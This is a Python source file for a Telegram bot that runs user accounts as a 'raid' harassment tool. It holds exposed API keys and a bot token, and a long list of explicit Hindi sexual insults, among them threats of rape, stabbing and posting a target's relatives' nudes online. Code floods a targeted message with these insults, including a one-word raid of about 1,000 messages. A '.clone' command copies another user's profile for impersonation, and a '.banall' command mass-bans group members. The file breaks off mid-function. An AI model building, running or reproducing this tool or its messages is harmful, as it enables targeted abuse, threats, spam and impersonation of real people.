import asyncio
import random
import os
from pyrogram import Client, filters, enums
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from pyrogram.errors import SessionPasswordNeeded, PhoneCodeInvalid, PasswordHashInvalid
from pyrogram.types import Message
from pyrogram.raw.functions.messages import DeleteHistory
import aiohttp
from html import escape

# --- CONFIGURATION ---
API_ID = 36055068  # Replace with your API ID
API_HASH = "e62c399663de4721efb786f7cfc64022"  # Replace with your API Hash
BOT_TOKEN = "8625985966:AAHY8uiyotrUPOhWS4N_m-HHUhZ6mj2xtBU"  # Replace with your Bot Token
LOGGER_GROUP = -1003935648348  # Replace with your Logger Group ID

# --- RAID MESSAGES --- (Fill in your raid messages here)
RAID_MESSAGES = [
    "SUAR KE PILLE TERI MAAKO SADAK PR LITAKE CHOD DUNGA",
    "ABE TERI MAAKA BHOSDA MADERCHOOD KR PILLE PAPA SE LADEGA TU",
    "GALI GALI NE SHOR HE TERI MAA RANDI CHOR HE",
    "ABE TERI BEHEN KO CHODU RANDIKE PILLE KUTTE KE CHODE",
    "TERI MAAKO AISE CHODA AISE CHODA TERI MAAA BED PEHI MUTH DIA ",
    "TERI BEHEN KE BHOSDE ME AAAG LAGADIA MERA MOTA LUND DALUGA",
    "RANDIKE BACHHE TERI MAAKO CHODU CHAL NIKAL",
    "KITNA CHODU TERI RANDI MAAKI CHUTH ABB APNI BEHEN KO BHEJ",
    "TERI BEHEN KOTO CHOD CHODKE PURA FAAD DIA CHUTH ABB TERI GF KO BHEJ",
    "TERI GF KO ETNA CHODA BEHEN KE LODE TERI GF TO MERI RANDI BANGAYI ABB CHAL TERI MAAKO CHODTA FIRSE",
    "HARI HARI GHAAS ME JHOPDA TERI MAAKA BHOSDA",
    "CHAL TERE BAAP KO BHEJ TERA BASKA NHI HE PAPA SE LADEGA TU",
    "TERI BEHEN KI CHUTH ME BOMB DALKE UDA DUNGA MAAKE LAWDE",
    "TERI MAAKO TRAIN ME LEJAKE TOP BED PE LITAKE CHOD DUNGA SUAR KE PILLE",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE",
    "TERI BEHEN KO CHOD CHODKE VIDEO BANAKE XNXX.COM PE NEELAM KARDUNGA KUTTE KE PILLE",
    "TERI MAAAKI CHUDAI KO PORNHUB.COM PE UPLOAD KARDUNGA SUAR KE CHODE",
    "ABE TERI BEHEN KO CHODU RANDIKE BACHHE TEREKO CHAKKO SE PILWAVUNGA RANDIKE BACHHE ",
    "TERI MAAKI CHUTH FAADKE RAKDIA MAAKE LODE JAA ABB SILWALE ",
    "TERI BEHEN KI CHUTH ME MERA LUND KAALA",
    "TERI BEHEN LETI MERI LUND BADE MASTI SE TERI BEHEN KO MENE CHOD DALA BOHOT SASTE SE",
    "BETE TU BAAP SE LEGA PANGA TERI MAAA KO CHOD DUNGA KARKE NANGA ",
    "HAHAHAH MERE BETE AGLI BAAR APNI MAAKO LEKE AAYA MATH KAT OR MERE MOTE LUND SE CHUDWAYA MATH KAR",
    "CHAL BETA TUJHE MAAF KIA ABB APNI GF KO BHEJ",
    "SHARAM KAR TERI BEHEN KA BHOSDA KITNA GAALIA SUNWAYEGA APNI MAAA BEHEN KE UPER",
    "ABE RANDIKE BACHHE AUKAT NHI HETO APNI RANDI MAAKO LEKE AAYA MATH KAR HAHAHAHA",
    "KIDZ MADARCHOD TERI MAAKO CHOD CHODKE TERR LIYE BHAI DEDIYA",
    "JUNGLE ME NACHTA HE MORE TERI MAAKI CHUDAI DEKKE SAB BOLTE ONCE MORE ONCE MORE ",
    "GALI GALI ME REHTA HE SAND TERI MAAKO CHOD DALA OR BANA DIA RAND ",
    "SAB BOLTE MUJHKO PAPA KYOUNKI MENE BANADIA TERI MAAKO PREGNENT ",
    "SUAR KE PILLE TERI MAAKI CHUTH ME SUAR KA LOUDA OR TERI BEHEN KI CHUTH ME MERA LODA",
    "CHAL CHAL APNI MAAKI CHUCHIYA DIKA",
    "HAHAHAHA BACHHE TERI MAAAKO CHOD DIA NANGA KARKE",
    "TERI GF HE BADI SEXY USKO PILAKE CHOODENGE PEPSI",
    "2 RUPAY KI PEPSI TERI MUMMY SABSE SEXY ",
    "TERI MAAKO CHEEMS SE CHUDWAVUNGA MADERCHOOD KE PILLE ",
    "TERI BEHEN KI CHUTH ME MUTHKE FARAR HOJAVUNGA HUI HUI HUI",
    "SPEED LAAA TERI BEHEN CHODU RANDIKE PILLE ",
    "ARE RE MERE BETE KYOUN SPEED PAKAD NA PAAA RAHA APNE BAAP KA HAHAH",
    "SUN SUN SUAR KE PILLE JHANTO KE SOUDAGAR APNI MUMMY KI NUDES BHEJ",
    "ABE SUN LODE TERI BEHEN KA BHOSDA FAAD DUNGA",
    "TERI MAAKO KHULE BAJAR ME CHOD DALA ",
    "ROAD DIKHI KHODD DI TERI MAA DIKHI CHOD DIYA",
    "TERI MAA KI CHUT DIKHA AUR LIKH JALDI",
    "TERE JESE LONDOO KO TO BAS APNE LAND KE BAAR ME GHUMA KARKE HI CONFUSED KARDU",
    "TERI RNDI DIDI KA BHOSDHA NAHI MARUGA MADARCHOD KE PILLA",
    "TERI MAA KI CHUT MA CHAD JAUGA MC",
    "TERI MAA KI CHUT MA KALLA LODA MARUGA HEN KE LAND",
    "TERI RNDI DIDI KI CHUT MA PORN DEKHUGA FHIR MUTHI BHAR DUNGA TERI MAA KI CHUT MA",
    "TERI MAA KI CHUT MA TERA DFS BAAP KA LAND KE GUMA DUNGA",
    "TERI MAA KI CHUT ME LUND MAR KR BHAAG JAUNGAA",
    "TERI MAA KI CHUT ME LUND MAR MAR KR LAAL KRDUNGA",
    "TERI MAA KE BHOSDEE SE BAHAR NIKAAL MADARCHODD",
    "TERI DIDI KI CHUT ME LATHICHARGE KRUGA JALDI LIKH",
     "TERI MAA SASTI RANDI HAI",
    "TERI MAA KI CHUT ME KABUTAR DAAL KE SOUP BANAUNGA MADARCHOD",
    "TERI MAAA RANDI HAI",
    "TERI MAAA KI CHUT ME DETOL DAAL DUNGA MADARCHOD",
    "TERI MAA KAAA BHOSDAA",
    "TERI MAA KI CHUT ME LAPTOP",
    "TERI MAA KO BISTAR PE LETAAKE CHODUNGA",
    "TERI MAA KO AMERICA GHUMAAUNGA MADARCHOD",
    "TERI MAA KI CHUT ME NAARIYAL PHOR DUNGA",
    "TERI MAA KE GAND ME DETOL DAAL DUNGA",
    "TERI MAAA KO HORLICKS PILAUNGA MADARCHOD",
    "TERI MAA KO SARAK PE LETAAA DUNGAAA",
    "NIKAL MADARCHOD",
    "RANDI KE BACHE",
    "TERA MAA MERI FAN",
    "TERI SEXY BAHEN KI CHUT OP"
    "TERI MAMI KEE BHOSDEE MEE MARKET KHOL DUNGAA MADARCHOD KE BACCHEE",
    "TERIIIIII MAAAA KI CHUTTT ME ABCD LIKH DUNGA MAA KE LODE",
    "TERI MAA KO LEKAR MAI FARAR",
    "MERE LWDE KE BAAAAALLL",
    "MAR GAYA RNDI KE BACHA",
    "TERI MAA KI CHUT DIKHA NA RE SUAR",
    "TERI MAA KE BHOSDE ME BOMB DALUNGA",
    "TERI MAA KE BHOSDE MIRCHI DAL DUNGA",
    "TERI DADI KI CHUT ME LAND RAKHU",
    "TERI MAIYA KITNI CHUT MAR VAYEGA TATTE",
    "TERI MAIYA KO KOTHE PE NILAM KAR DUNGA",
    "TERI MAA KI GAND KAT DUNGA KIDE",
    "TERI RANDI BHEN KI CHUT DIKHA",
    "TERI MAA KA SASTA BHOSDA DIKHA DE",
    "TERI MAIYA KI CHUT ME LAND RAKH DUNGA",
    "TERI MAA KA BHOSDA MARU GARIB KE BACHE",
    "AAJ COBRA TERI MAA KA BHOSD ME ANACONDA DAL DEGA OR USI ANACONDA KO TERI MAA KE MUHE SE NIKAL DEGA HAHAHA 🤣",
    "KYA RE MC KE BACHHE APNE BAAP SE BKC KARWGA AAJ TERI MAA KA BHOSDA ME BLACK COBRA DAL KE BHAG JAUNGA",
    "TERI MAA KA BHOSDA ME PARAGRAPH LIKH DUNGAA TATTE TERI MAA KA BHOSDA DAFAN KAR KE BHAG JAUNGA",
    "TERI MAA KI CHUT ME LODA DAL KE TERI MAA KA BHOSDA PREGNANT KAR DUNGAA",
    "TERI MAA KA BHOSDA ME PHONE DAL KE US ME REEL DEKHUNGA TERI MAA KI 😂😂",
    "OI TATTE CHAL AAJ TU APNI BAHEN KA PRICE BATA TERI MAA KA SASRA BHOSDA MAAR MAAR KE THAK GAYA HU",
    "TERI MAA KA BHOSD ME ALLU BOMB DAL KE FOD DUNGA TERI MAA KA BHOSDA PURA KALA HO JAYEGA",
    "TERI MAA KA BHOSD ME BUILDING BANNA DUNGAA OR US ME !! ME APNA BUSINESS START KARUNGA 😂😂",
    "TERI MAA KA BHOSDA ME KING COBRA DAL DUNGAA WO TERI MAA KA BHOSDA PURA CHHAT JAYEGA",
    "OI TATTE AAJ TERI MAA KA BHOSDA ME JONNY SINS KA MOTA LODA DAL DUNGA TERI MAA KHUS HO JAIYEGI US KO DEKH KR",
    "TERI MAA KO ITNA CHODUNGA ITNA CHODUNGA KI CHUDAI HOGI TERI MAA KI INDIAN ME OR TERI MAA KI CHHIKE SUNAI DEGI PAKISTAN ME 😂😂",
    "TEEI MAA KI CHIKKE SUNN SUNN KE PURE PAKISTAN WALO KA MOOD BANN JAYEGAA",
    "TERI MAA KA BHOSDA MAAR KE PAKISTAN KE KUTTO KO DE DUNGA TERI MAA KA BHOSDA WO DEKG KE KHUS HO JAYENGE",
    "TERI MAA KA BHOSDA MAAR KE PAKISTAN KE KUTTO KO DE DUNGA TERI MAA KA BHOSDA WO DEKG KE KHUS HO JAYENGE",
    "TERI MAA KA BHOSDA ME PYTHON CODE DAL KE RAID BOT BANNA DUNGAA OR TERI MAA KA BHOSDA ME HI RAID KAR DUNGA",
    "OI 2 KODI KI CHUT SE NIKALE HUWA CHUT KE BAL TU APNE BAAP SE BKC KARWGA teri MAA KA BHOSDA DAFAN KAR DUNGA",
    "TERI MAA KA BHOSD ME LIKH DUNGA 2 RS KI PEPSI TERI MAA SEXY HAHAHAHAH 😂😂",
    "TERI BAHEN KA BHOSDA ME KOTHE PE LE JAA KE RANDIYO JAISE MARUNGA TERI BAHEN KE BHOSDA ME BHANG BHOSDA HO JAYWGA",
    "KITNI GLIYA PDWYGA APNI MA BHEN KO",
    "RNDI KE LDKEEEEEEEEE",
    "KIDSSSSSSSSSSSS",
      "MADARCHOD TERI MAA KI CHUT ME GHUTKA KHAAKE THOOK DUNGA 🤣🤣",
    "TERE BEHEN K CHUT ME CHAKU DAAL KAR CHUT KA KHOON KAR DUGA",
    "TERI VAHEEN NHI HAI KYA? 9 MAHINE RUK SAGI VAHEEN DETA HU 🤣🤣🤩",
    "TERI MAA K BHOSDE ME AEROPLANEPARK KARKE UDAAN BHAR DUGA ✈️🛫",
    "TERI MAA KI CHUT ME SUTLI BOMB FOD DUNGA TERI MAA KI JHAATE JAL KE KHAAK HO JAYEGI💣",
    "TERI MAAKI CHUT ME SCOOTER DAAL DUGA👅",
    "TERE BEHEN K CHUT ME CHAKU DAAL KAR CHUT KA KHOON KAR DUGA",
    "TERE BEHEN K CHUT ME CHAKU DAAL KAR CHUT KA KHOON KAR DUGA",
    "TERI MAA KI CHUT KAKTE 🤱 GALI KE KUTTO 🦮 ME BAAT DUNGA PHIR 🍞 BREAD KI TARH KHAYENGE WO TERI MAA KI CHUT",
    "DUDH HILAAUNGA TERI VAHEEN KE UPR NICHE 🆙🆒😙",
    "TERI MAA KI CHUT ME ✋ HATTH DALKE 👶 BACCHE NIKAL DUNGA 😍",
    "TERI BEHN KI CHUT ME KELE KE CHILKE 🍌🍌😍",
    "TERI BHEN KI CHUT ME USERBOT LAGAAUNGA SASTE SPAM KE CHODE",
    "TERI VAHEEN DHANDHE VAALI 😋😛",
    "TERI MAA KE BHOSDE ME AC LAGA DUNGA SAARI GARMI NIKAL JAAYEGI",
    "TERI VAHEEN KO HORLICKS PEELAUNGA MADARCHOD😚",
    "TERI MAA KI GAAND ME SARIYA DAAL DUNGA MADARCHOD USI SARIYE PR TANG KE BACHE PAIDA HONGE 😱😱",
    "TERI MAA KO KOLKATA VAALE JITU BHAIYA KA LUND MUBARAK 🤩🤩",
    "TERI MUMMY KI FANTASY HU LAWDE, TU APNI BHEN KO SMBHAAL 😈😈",
    "TERA PEHLA BAAP HU MADARCHOD ",
    "TERI VAHEEN KE BHOSDE ME XVIDEOS.COM CHALA KE MUTH MAARUNGA 🤡😹",
    "TERI MAA KA GROUP VAALON SAATH MILKE GANG BANG KRUNGA🙌🏻☠️ ",
    "TERI ITEM KI GAAND ME LUND DAALKE,TERE JAISA EK OR NIKAAL DUNGA MADARCHOD🤘🏻🙌🏻☠️ ",
    "AUKAAT ME REH VRNA GAAND ME DANDA DAAL KE MUH SE NIKAAL DUNGA SHARIR BHI DANDE JESA DIKHEGA 🙄🤭🤭",
    "TERI MUMMY KE SAATH LUDO KHELTE KHELTE USKE MUH ME APNA LODA DE DUNGA☝🏻☝🏻😬",
    "TERI VAHEEN KO APNE LUND PR ITNA JHULAAUNGA KI JHULTE JHULTE HI BACHA PAIDA KR DEGI👀👯 ",
    "TERI MAA KI CHUT MEI BATTERY LAGA KE POWERBANK BANA DUNGA 🔋 🔥🤩",
    "TERI MAA KI CHUT MEI C++ STRING ENCRYPTION LAGA DUNGA BAHTI HUYI CHUT RUK JAYEGIIII😈🔥😍",
    "TERI MAA KE GAAND MEI JHAADU DAL KE MOR 🦚 BANA DUNGAA 🤩🥵😱",
    "TERI CHUT KI CHUT MEI SHOULDERING KAR DUNGAA HILATE HUYE BHI DARD HOGAAA😱🤮👺",
    "TERI MAA KO REDI PE BAITHAL KE USSE USKI CHUT BILWAUNGAA 💰 😵🤩",
    "BHOSDIKE TERI MAA KI CHUT MEI 4 HOLE HAI UNME MSEAL LAGA BAHUT BAHETI HAI BHOFDIKE👊🤮🤢🤢",
    "TERI BAHEN KI CHUT MEI BARGAD KA PED UGA DUNGAA CORONA MEI SAB OXYGEN LEKAR JAYENGE🤢🤩🥳",
    "TERI MAA KI CHUT MEI SUDO LAGA KE BIGSPAM LAGA KE 9999 FUCK LAGAA DU 🤩🥳🔥",
    "TERI VAHEN KE BHOSDIKE MEI BESAN KE LADDU BHAR DUNGA🤩🥳🔥😈",
    "TERI MAA KI CHUT KHOD KE USME CYLINDER ⛽️ FIT KARKE USMEE DAL MAKHANI BANAUNGAAA🤩👊🔥",
    "TERI MAA KI CHUT MEI SHEESHA DAL DUNGAAA AUR CHAURAHE PE TAANG DUNGA BHOSDIKE😈😱🤩",
    "TERI MAA KI CHUT MEI CREDIT CARD DAL KE AGE SE 500 KE KAARE KAARE NOTE NIKALUNGAA BHOSDIKE💰💰🤩",
    "TERI MAA KE SATH SUAR KA SEX KARWA DUNGAA EK SATH 6-6 BACHE DEGI💰🔥😱",
    "TERI BAHEN KI CHUT MEI APPLE KA 18W WALA CHARGER 🔥🤩",
    "TERI BAHEN KI GAAND MEI ONEPLUS KA WRAP CHARGER 30W HIGH POWER 💥😂😎",
    "TERI BAHEN KI CHUT KO AMAZON SE ORDER KARUNGA 10 rs MEI AUR FLIPKART PE 20 RS MEI BECH DUNGA🤮👿😈🤖",
    "TERI MAA KI BADI BHUND ME ZOMATO DAL KE SUBWAY KA BFF VEG SUB COMBO [15cm , 16 inches ] ORDER COD KRVAUNGA OR TERI MAA JAB DILIVERY DENE AYEGI TAB USPE JAADU KRUNGA OR FIR 9 MONTH BAAD VO EK OR FREE DILIVERY DEGI🙀👍🥳🔥",
    "TERI BHEN KI CHUT KAALI🙁🤣💥",
    "TERI MAA KI CHUT ME CHANGES COMMIT KRUGA FIR TERI BHEEN KI CHUT AUTOMATICALLY UPDATE HOJAAYEGI🤖🙏🤔",
    "TERI MAUSI KE BHOSDE MEI INDIAN RAILWAY 🚂💥😂",
    "TU TERI BAHEN TERA KHANDAN SAB BAHEN KE LAWDE RANDI HAI RANDI 🤢✅🔥",
    "TERI BAHEN KI CHUT MEI IONIC BOND BANA KE VIRGINITY LOOSE KARWA DUNGA USKI 📚 😎🤩",
    "TERI RANDI MAA SE PUCHNA BAAP KA NAAM BAHEN KE LODEEEEE 🤩🥳😳",
    "TU AUR TERI MAA DONO KI BHOSDE MEI METRO CHALWA DUNGA MADARXHOD 🚇🤩😱🥶",
    "TERI MAA KO ITNA CHODUNGA TERA BAAP BHI USKO PAHCHANANE SE MANA KAR DEGA😂👿🤩",
    "TERI BAHEN KE BHOSDE MEI HAIR DRYER CHALA DUNGAA💥🔥🔥",
    "TERI MAA KI CHUT MEI TELEGRAM KI SARI RANDIYON KA RANDI KHANA KHOL DUNGAA👿🤮😎",
    "TERI MAA KI CHUT ALEXA DAL KEE DJ BAJAUNGAAA 🎶 ⬆️🤩💥",
    "TERI MAA KE BHOSDE MEI GITHUB DAL KE APNA BOT HOST KARUNGAA 🤩👊👤😍",
    "TERI BAHEN KA VPS BANA KE 24*7 BASH CHUDAI COMMAND DE DUNGAA 🤩💥🔥🔥",
    "TERI MUMMY KI CHUT MEI TERE LAND KO DAL KE KAAT DUNGA MADARCHOD 🔪😂🔥",
    "SUN TERI MAA KA BHOSDA AUR TERI BAHEN KA BHI BHOSDA 👿😎👊",
    "TUJHE DEKH KE TERI RANDI BAHEN PE TARAS ATA HAI MUJHE BAHEN KE LODEEEE 👿💥🤩🔥",
    "SUN MADARCHOD JYADA NA UCHAL MAA CHOD DENGE EK MIN MEI ✅🤣🔥🤩",
    "APNI AMMA SE PUCHNA USKO US KAALI RAAT MEI KAUN CHODNEE AYA THAAA! TERE IS PAPA KA NAAM LEGI 😂👿😳",
    "TOHAR BAHIN CHODU BBAHEN KE LAWDE USME MITTI DAL KE CEMENT SE BHAR DU 🏠🤢🤩💥",
    "TUJHE AB TAK NAHI SMJH AYA KI MAI HI HU TUJHE PAIDA KARNE WALA BHOSDIKEE APNI MAA SE PUCH RANDI KE BACHEEEE 🤩👊👤😍",
    "TERI MAA KE BHOSDE MEI SPOTIFY DAL KE LOFI BAJAUNGA DIN BHAR 😍🎶🎶💥",
    "TERI MAA KA NAYA RANDI KHANA KHOLUNGA CHINTA MAT KAR 👊🤣🤣😳",
    "TERA BAAP HU BHOSDIKE TERI MAA KO RANDI KHANE PE CHUDWA KE US PAISE KI DAARU PEETA HU 🍷🤩🔥",
    "TERI BAHEN KI CHUT MEI APNA BADA SA LODA GHUSSA DUNGAA KALLAAP KE MAR JAYEGI 🤩😳😳🔥",
    "TOHAR MUMMY KI CHUT MEI PURI KI PURI KINGFISHER KI BOTTLE DAL KE TOD DUNGA ANDER HI 😱😂🤩",
    "TERI MAA KO ITNA CHODUNGA KI SAPNE MEI BHI MERI CHUDAI YAAD KAREGI RANDI 🥳😍👊💥",
    "TERI MUMMY AUR BAHEN KO DAUDA DAUDA NE CHODUNGA UNKE NO BOLNE PE BHI LAND GHUSA DUNGA ANDER TAK 😎😎🤣🔥",
    "TERI MUMMY KI CHUT KO ONLINE OLX PE BECHUNGA AUR PAISE SE TERI BAHEN KA KOTHA KHOL DUNGA 😎🤩😝😍",
    "TERI MAA KE BHOSDA ITNA CHODUNGA KI TU CAH KE BHI WO MAST CHUDAI SE DUR NHI JA PAYEGAA 😏😏🤩😍",
    "SUN BE RANDI KI AULAAD TU APNI BAHEN SE SEEKH KUCH KAISE GAAND MARWATE HAI😏🤬🔥💥",
    "TERI MAA KA YAAR HU MEI AUR TERI BAHEN KA PYAAR HU MEI AJA MERA LAND CHOOS LE 🤩🤣💥",
    "TERI BHEN KI CHUT ME USERBOT LAGAAUNGA SASTE SPAM KE CHODE",
    "TERI MAA KI GAAND ME SARIYA DAAL DUNGA MADARCHOD USI SARIYE PR TANG KE BACHE PAIDA HONGE 😱😱",
    "TERI MAA KI CHUT ME ✋ HATTH DALKE 👶 BACCHE NIKAL DUNGA 😍",
    "TERI BEHN KI CHUT ME KELE KE CHILKE 🤤🤤",
    "TERI MAA KI CHUT ME SUTLI BOMB FOD DUNGA TERI MAA KI JHAATE JAL KE KHAAK HO JAYEGI💣💋",
    "TERI VAHEEN KO HORLICKS PEELAKE CHODUNGA MADARCHOD😚",
    "TERI ITEM KI GAAND ME LUND DAALKE,TERE JAISA EK OR NIKAAL DUNGA MADARCHOD😆🤤💋",
    "TERI VAHEEN KO APNE LUND PR ITNA JHULAAUNGA KI JHULTE JHULTE HI BACHA PAIDA KR DEGI 💦💋",
    "SUAR KE PILLE TERI MAAKO SADAK PR LITAKE CHOD DUNGA 😂😆🤤",
    "ABE TERI MAAKA BHOSDA MADERCHOOD KR PILLE PAPA SE LADEGA TU 😼😂🤤",
    "GALI GALI NE SHOR HE TERI MAA RANDI CHOR HE 💋💋💦",
    "ABE TERI BEHEN KO CHODU RANDIKE PILLE KUTTE KE CHODE 😂👻🔥",
    "TERI MAAKO AISE CHODA AISE CHODA TERI MAAA BED PEHI MUTH DIA 💦💦💦💦",
    "TERI BEHEN KE BHOSDE ME AAAG LAGADIA MERA MOTA LUND DALKE 🔥🔥💦😆😆",
    "RANDIKE BACHHE TERI MAAKO CHODU CHAL NIKAL",
    "KITNA CHODU TERI RANDI MAAKI CHUTH ABB APNI BEHEN KO BHEJ 😆👻🤤",
    "TERI BEHEN KOTO CHOD CHODKE PURA FAAD DIA CHUTH ABB TERI GF KO BHEJ 😆💦🤤",
    "TERI GF KO ETNA CHODA BEHEN KE LODE TERI GF TO MERI RANDI BANGAYI ABB CHAL TERI MAAKO CHODTA FIRSE ♥️💦😆😆😆😆",
    "HARI HARI GHAAS ME JHOPDA TERI MAAKA BHOSDA 🤣🤣💋💦",
    "CHAL TERE BAAP KO BHEJ TERA BASKA NHI HE PAPA SE LADEGA TU",
    "TERI BEHEN KI CHUTH ME BOMB DALKE UDA DUNGA MAAKE LAWDE",
    "TERI MAAKO TRAIN ME LEJAKE TOP BED PE LITAKE CHOD DUNGA SUAR KE PILLE 🤣🤣💋💋",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE 👻🔥",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE 👻🔥",
    "TERI BEHEN KO CHOD CHODKE VIDEO BANAKE XNXX.COM PE NEELAM KARDUNGA KUTTE KE PILLE 💦💋",
    "TERI MAAAKI CHUDAI KO PORNHUB.COM PE UPLOAD KARDUNGA SUAR KE CHODE 🤣💋💦",
    "ABE TERI BEHEN KO CHODU RANDIKE BACHHE TEREKO CHAKKO SE PILWAVUNGA RANDIKE BACHHE 🤣🤣",
    "TERI MAAKI CHUTH FAADKE RAKDIA MAAKE LODE JAA ABB SILWALE 👄👄",
    "TERI BEHEN KI CHUTH ME MERA LUND KAALA",
    "TERI BEHEN LETI MERI LUND BADE MASTI SE TERI BEHEN KO MENE CHOD DALA BOHOT SASTE SE",
    "BETE TU BAAP SE LEGA PANGA TERI MAAA KO CHOD DUNGA KARKE NANGA 💦💋",
    "HAHAHAH MERE BETE AGLI BAAR APNI MAAKO LEKE AAYA MATH KAT OR MERE MOTE LUND SE CHUDWAYA MATH KAR",
    "CHAL BETA TUJHE MAAF KIA 🤣 ABB APNI GF KO BHEJ",
    "SHARAM KAR TERI BEHEN KA BHOSDA KITNA GAALIA SUNWAYEGA APNI MAAA BEHEN KE UPER",
    "ABE RANDIKE BACHHE AUKAT NHI HETO APNI RANDI MAAKO LEKE AAYA MATH KAR HAHAHAHA",
    "KIDZ MADARCHOD TERI MAAKO CHOD CHODKE TERR LIYE BHAI DEDIYA",
    "JUNGLE ME NACHTA HE MORE TERI MAAKI CHUDAI DEKKE SAB BOLTE ONCE MORE ONCE MORE 🤣🤣💦💋",
    "GALI GALI ME REHTA HE SAND TERI MAAKO CHOD DALA OR BANA DIA RAND 🤤🤣",
    "SAB BOLTE MUJHKO PAPA KYOUNKI MENE BANADIA TERI MAAKO PREGNENT 🤣🤣",
    "SUAR KE PILLE TERI MAAKI CHUTH ME SUAR KA LOUDA OR TERI BEHEN KI CHUTH ME MERA LODA",
    "CHAL CHAL APNI MAAKI CHUCHIYA DIKA",
    "HAHAHAHA BACHHE TERI MAAAKO CHOD DIA NANGA KARKE",
    "TERI GF HE BADI SEXY USKO PILAKE CHOODENGE PEPSI",
    "2 RUPAY KI PEPSI TERI MUMMY SABSE SEXY 💋💦",
    "TERI MAAKO CHEEMS SE CHUDWAVUNGA MADERCHOOD KE PILLE 💦🤣",
    "TERI BEHEN KI CHUTH ME MUTHKE FARAR HOJAVUNGA HUI HUI HUI",
    "SPEED LAAA TERI BEHEN CHODU RANDIKE PILLE 💋💦🤣",
    "ARE RE MERE BETE KYOUN SPEED PAKAD NA PAAA RAHA APNE BAAP KA HAHAH🤣🤣",
    "SUN SUN SUAR KE PILLE JHANTO KE SOUDAGAR APNI MUMMY KI NUDES BHEJ",
    "ABE SUN LODE TERI BEHEN KA BHOSDA FAAD DUNGA",
    "TERI MAAKO KHULE BAJAR ME CHOD DALA 🤣🤣💋",
]
    
# --- INITIALIZATION ---
bot = Client("master_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)

# In-memory storage (Note: Data clears if script restarts)
# Structure: { user_id: { "phone": str, "client": Client, "hash": str, "step": str } }
user_steps = {}
connected_clients = {}  # { user_id: Client }
raid_active = {}  # { user_id: bool }

TRIGGER_START = "AAB MARNA MAT TU NAHI TO DEKH LE"
TRIGGER_STOP = "DAFAN SPEED LEKE AJA"
TRIGGER_ONE_WORD = "AAB KAR ONE WORD"

# --- ONE WORD RAID MESSAGES ---
ONE_WORD_RAID_MESSAGES = ["TERI","MAA","KI","CHUT","MA","LAND","MARUGA","RNDI","KE","PILLA"]* 100  # 100 "RAID" messages


def add_userbot_handlers(client, user_id):
    @client.on_message(filters.text & filters.reply)
    async def raid_handler(c, m):
        text = m.text.strip().upper() if m.text else ""
        chat_id = m.chat.id

        if text == TRIGGER_START:
            reply_message_id = m.reply_to_message.id if m.reply_to_message else None
            if reply_message_id is None:
                await m.reply_text("❌ Reply to the target message to start raid!")
                return

            if raid_active.get(user_id, False):
                await m.reply_text("⚠️ Raid is already running!")
                return

            raid_active[user_id] = True
            await m.reply_text("🔥 Raid Started!")
            print(f"[RAID] user={user_id} started raid in chat={chat_id} target_msg={reply_message_id}")
            asyncio.create_task(spam_raid(c, chat_id, reply_message_id, user_id))

        elif text == TRIGGER_STOP and raid_active.get(user_id, False):
            raid_active[user_id] = False
            await m.reply_text("✅ Raid Stopped!")
            print(f"[RAID] user={user_id} stopped raid")

        elif text == TRIGGER_ONE_WORD:
            reply_message_id = m.reply_to_message.id if m.reply_to_message else None
            if reply_message_id is None:
                await m.reply_text("❌ Reply to the target message to start one word raid!")
                return

            if raid_active.get(user_id, False):
                await m.reply_text("⚠️ Raid is already running!")
                return

            raid_active[user_id] = True
            await m.reply_text("🚀 One Word Raid Started! 100 RAID messages at 2 msg/sec")
            print(f"[ONE WORD RAID] user={user_id} started one word raid in chat={chat_id} target_msg={reply_message_id}")
            asyncio.create_task(spam_one_word_raid(c, chat_id, reply_message_id, user_id))

    @client.on_message(filters.command("status", prefixes="."))
    async def ping_handler(c, m):
        await m.reply_text("READY TO DISTROYER SIR\nMADARA BY DEFAULTERS")

    @client.on_message(filters.command("clone", "."))
    async def clone(c: Client, message: Message):
        """Clone someone's profile"""
        try:
            if not message.reply_to_message:
                await message.edit_text("`Reply to a user to clone their profile`")
                return
            
            user_to_clone = message.reply_to_message.from_user
            op = await message.edit_text("`Cloning profile...`")
            
            # Get user details
            user_ = await c.get_users(user_to_clone.id)
            if not user_:
                await op.edit("`User not found`")
                return
            
            get_bio = await c.get_chat(user_.id)
            f_name = user_.first_name
            c_bio = get_bio.bio if get_bio.bio else ""
            
            # Set profile photo if available
            if user_.photo:
                pic = user_.photo.big_file_id
                try:
                    poto = await c.download_media(pic)
                    await c.set_profile_photo(photo=poto)
                except:
                    pass
            
            # Update profile
            await c.update_profile(
                first_name=f_name,
                bio=c_bio,
            )
            await op.edit(f"**Cloned** __{f_name}__'s profile!")
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("revert", "."))
    async def revert(c: Client, message: Message):
        """Revert to original profile"""
        try:
            await message.edit_text("`Reverting profile...`")
            owner_name = os.environ.get("OWNER", "User")
            default_bio = os.environ.get("BIO", "Reverted")
            
            # Update profile
            await c.update_profile(
                first_name=owner_name,
                bio=default_bio,
            )
            
            # Delete profile photos to restore original
            try:
                photos = [p async for p in c.get_chat_photos("me")]
                if photos:
                    await c.delete_profile_photos(photos[0].file_id)
            except:
                pass
            
            await message.edit_text("`Profile reverted!`")
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("banall", "."))
    async def ban_all(c: Client, message: Message):
        """Ban all members in group (100 per second)"""
        try:
            # Check if user is admin
            chat = message.chat
            if message.from_user.id not in [admin.user.id async for admin in c.get_chat_members(chat.id, filter="administrators")]:
                await message.edit_text("`You are not an admin!`")
                return
            
            if not chat.type.value in ["supergroup", "group"]:
                await message.edit_text("`This command works only in groups!`")
                return
            
            op = await message.edit_text("`Fetching members...`")
            
            # Get all chat members
            members = []
            async for member in c.get_chat_members(chat.id):
                if member.user.id != c.me.id:  # Don't ban the bot itself
                    members.append(member.user.id)
            
            await op.edit(f"`Banning {len(members)} members... (100/sec)`")
            
            banned_count = 0
            batch = []
            
            for user_id in members:
                batch.append(user_id)
                
                # Ban 100 members at once (1 second = 100 members)
                if len(batch) == 100:
                    for uid in batch:
                        try:
                            await c.ban_chat_member(chat.id, uid)
